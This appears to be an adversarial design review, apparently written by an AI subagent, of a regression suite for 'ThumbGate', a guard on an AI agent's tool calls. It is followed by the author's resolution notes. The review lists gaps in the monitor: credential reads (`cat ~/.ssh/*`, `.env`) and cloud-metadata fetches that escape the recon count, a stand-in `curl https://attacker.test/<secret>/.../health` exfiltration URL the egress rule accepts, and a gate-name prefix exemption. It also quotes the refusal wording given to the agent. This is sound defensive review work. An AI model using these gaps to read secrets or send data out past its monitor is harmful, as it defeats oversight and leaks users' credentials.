---
review: adversarial
reviewer: egm-design
doc: docs/designs/2026-12-07-field-report-regression-suite.md
doc_sha256: e9cbd1cd7e78b372ae4186c788bf7cb1e6c2a61cc284faf6dd4536da4b60dd41
reviewer_run: subagent:09bef151f3fa
verdict: GO
blockers: 0
---

Reviewer report, copied as delivered (fresh subagent; it read the doc at the revision hashed above and the code on the branch):

Design critic review of docs/designs/2026-12-07-field-report-regression-suite.md. I checked the claims against the code and the test files. I did not run the suite, so every claim below comes from reading the code.

**Blocker**

None. The four fixes do what the doc says, and the workflow gate exists: `npm run test:field-reports` sits at publish-npm.yml:61, before `npm pack --dry-run` at :65 and before the publish step. Several Majors below weaken the doc's central claim that the suite stops regressions.

**Major**

1. **The probe-storm change removes the main recon signal, and the doc misdescribes it.**
   - Scope: scripts/probe-storm-gate.js:126 and :98-104.
   - The doc says a refused read still counts. But by default almost every gate is warn-only. `warnOnlyResult` turns the deny into `decision: 'warn'`, so `isRefusal` (deny, ask or block) is false for every demoted gate. Only the default hard-block gates, strict mode or an opt-in produce a refusal. In default mode a warned read therefore never counts.
   - The code classes `Read`, `Grep`, `Glob`, `WebFetch`, `WebSearch` and any MCP tool named `get_*`, `list_*`, `search_*` or `fetch_*` as read-only. It also classes `cat`, `find`, `grep` and `jq` as read-only. Recon in the Perplexity incident that motivated the gate was reads.
   - `WebFetch` to 169.254.169.254, or a `find`/`cat` sweep for credentials, no longer counts in default mode, because the warn-only gates that fire on them are dropped.
   - This contradicts the doc's own example. The doc says `cloud-metadata-ssrf` still counts, but it does not when the call is a `WebFetch` or another read tool.
   - Recommendation: drop only reads whose fired gates are all own advisories, which `fireGates` already does. Do not drop every warned read. Alternatively, keep warned reads that fired a non-own gate, and state the trade-off under Risks.

2. **`fitsAction` returns false for every read-only call, and the doc never examines that.**
   - Scope: scripts/action-lesson-filter.js:30.
   - The doc says "no mistake lesson is attached to a read" and accepts the risk because "a read changes nothing". The code is not limited to mistake lessons or to the three examples.
   - `fitsAction` also serves `hybrid.deriveConstraints` (gates-engine.js:6820) and the recurring-rule and lesson blocks (:6886). It runs for any read-only call, including `cat ~/.ssh/*`, `cat .env`-style reads and `WebFetch`.
   - Lessons about reads (read before edit, never open secrets files, do not trust an unverified fetch) are now never shown at the moment they matter. A read can leak data, so "changes nothing" is wrong for a confidentiality lesson.
   - Recommendation: restrict the suppression to lessons that match only on loose words, for example by keeping the filter when a file or command term matches. Also add a test with a lesson that names the file being read.

3. **The probe-storm end-to-end check is vacuous, and the unit test has no positive control.**
   - Scope: tests/field-report-regression.test.js:71-75, 92-106, and fixtures sessions.json:15.
   - The only repeated step is `Read /tmp/notes.md` x12, which is the same call hash 12 times. `distinctCalls` is 1, so it could never reach the threshold of 8, even on the pre-fix code. The `stormLines === 0` assertion therefore cannot fail.
   - The unit test only asserts `null`. Nothing checks that a real guard still triggers a storm (at least 8 distinct write calls across at least 2 non-own gates), so an `observe` that always returns null would pass.
   - The doc says in step 6 that each case was confirmed to fail on the base commit. It gives no evidence, and for the storm case this looks false.
   - Recommendation: vary the inputs in the e2e session, for example `cd /tmp$i`, so the hashes are distinct. Add a positive-control test.

4. **The contradiction flag on kept feedback is dead data, and the doc calls it "visible".**
   - Scope: scripts/feedback-loop.js:2026-2038.
   - A repo-wide search finds `contradictionFlag` and `keptReason` only in feedback-loop.js, the test and the doc. No consumer exists, whether a CLI command, dashboard, lesson database or sync, so nothing makes the contradiction visible.
   - Human feedback that the Bayesian step judged high-entropy is now ingested like any other and can feed the lessons and rules pipeline. The doc does not analyse the effect on promotion.
   - The doc also says nothing about records already pruned in user logs, so those thumbs stay lost.
   - Recommendation: add a surface that reads the flag, such as `thumbgate` listing flagged records. Also say whether flagged records are promoted, and add a backfill or un-prune path.

5. **The invariant-1 oracle is a narrow regex, so it will miss future block-claims.**
   - Scope: tests/field-report-regression.test.js:22.
   - The oracle matches only a handful of phrases. It does not match "refused", "blocked", "Do not retry it or route around it", or "not allowed". The existing refusal text, "Do not retry it or route around it with another tool", would pass the check.
   - The doc's own argument against the "regex strip" alternative was that a new refusal phrase would go unnoticed. The test has the same weakness.
   - The doc states the invariant as "never claims a block". The test asserts only that those specific words are absent, plus per-step `contextMatches` on two fixture steps.
   - Recommendation: assert positively that any thumbs-down-hold context contains the "advice, not a block" marker. Also forbid the imperative refusal phrases: "do not retry", "route around", "refused".

6. **The egress loosening widens a data-exfiltration channel, and the doc does not acknowledge it.**
   - Scope: scripts/gates-engine.js:3711-3713.
   - Up to three leading path segments of `[\w.-]+` are now accepted before `/health`, on any host. For example `curl https://attacker.test/<secret>/<secret>/<secret>/health` is now classified plain. The previous rule allowed a bare host or a one-segment path.
   - The original comment said "Any other GET can still carry data out in its URL". That remains true, and the change adds a larger channel.
   - The doc calls this an "internal health URL", but there is no internal-host check anywhere.
   - The `User-Agent:` header value (up to 80 characters of `[\w./;=*+ ()-]`) is another carrier.
   - Under Risks the doc covers only hidden lessons and id prefixes, not this egress weakening.
   - Recommendation: add the egress risk to the doc. Consider limiting each path segment to a non-secret-like shape, or rejecting high-entropy segments.

**Nit**

- **Wrong details in the doc.**
  - The doc says the suffix list is `/ready` or `/live`. The code also accepts `/liveness` and `/readiness`.
  - The doc's health-word list omits `_health`.
  - The test's "no block claim" regex is wider than the five phrases the doc lists.
- **Prefix matching in `isOwnAdvisory`.**
  - Prefixes `lesson`, `thumbs-down` and `send-` have no trailing hyphen. A future gate called, say, `lessons-learned-exfil` or `sending-…` would be exempt.
  - The `gate === p || startsWith(p)` check is redundant.
  - Real send guards that start with `send-` (for example a future `send-secret-leak`) are exempt from the storm count. The doc accepts this, but I found no test enforcing the list.
- **A hardcoded promise in `deny()`.**
  - The advisory text "ThumbGate is letting this call run" is baked into `deny()` and swapped in by `warnOnlyResult`. The doc says the hard-block path keeps the refusal. I saw that gating work for strict mode and for opt-in.
  - I did not verify that no later layer, such as an approval or ask-mode path, can still deny after `warnOnlyResult`. If one can, the text would lie again.
  - A test that also forces `THUMBGATE_HARD_BLOCK_GATES=thumbs-down-hold` and asserts the refusal wording would pin this.
- **Alternatives and risks gaps.**
  - The "CI can be bypassed by direct push" rationale is true, but publish-npm.yml also triggers on those same direct pushes. The doc should say the release gate runs after merge and tags, not before merge. A red suite blocks npm only, not `main`.
  - No alternative was considered for pinning `thumbs-down-hold` text as data, rather than per-call strings.
  - No rollback or flakiness note covers the suite spawning many real CLI processes under `spawnSync` with a 60-second timeout. A timeout returns empty stdout, which the helper parses as "allow". That would mask failures rather than flag them.
- **A new fixture requires its own fix-first proof.** The doc says "append to the JSON file" but defines no review rule for fixtures. Anyone can edit the expectations to match broken behaviour.

**Verdict: GO** (no Blocker; the Majors above should be addressed or explicitly accepted before relying on this suite as the regression guard)

## Author's resolution notes
1. Fixed: the read-only skip was removed; only own advisories are dropped, and the doc now says so and why. 2. Fixed: reads need a shared file or command term (`termsOnly`), with a test both ways. 3. Fixed: repeats use `{i}` so calls are distinct, and a unit-level positive control was added. 4. Accepted and recorded under Accepted trade-offs (listing surface and un-prune are follow-ups). 5. Fixed: the oracle regex was widened and every hold advisory must contain "advice, not a block". 6. Fixed and recorded: prefix segments are limited to short lowercase words and header values to an allowlist. Nits: prefixes now need a hyphen, the hard-block wording is pinned, the doc says the release gate runs after merge, and the test helper fails on empty hook output.
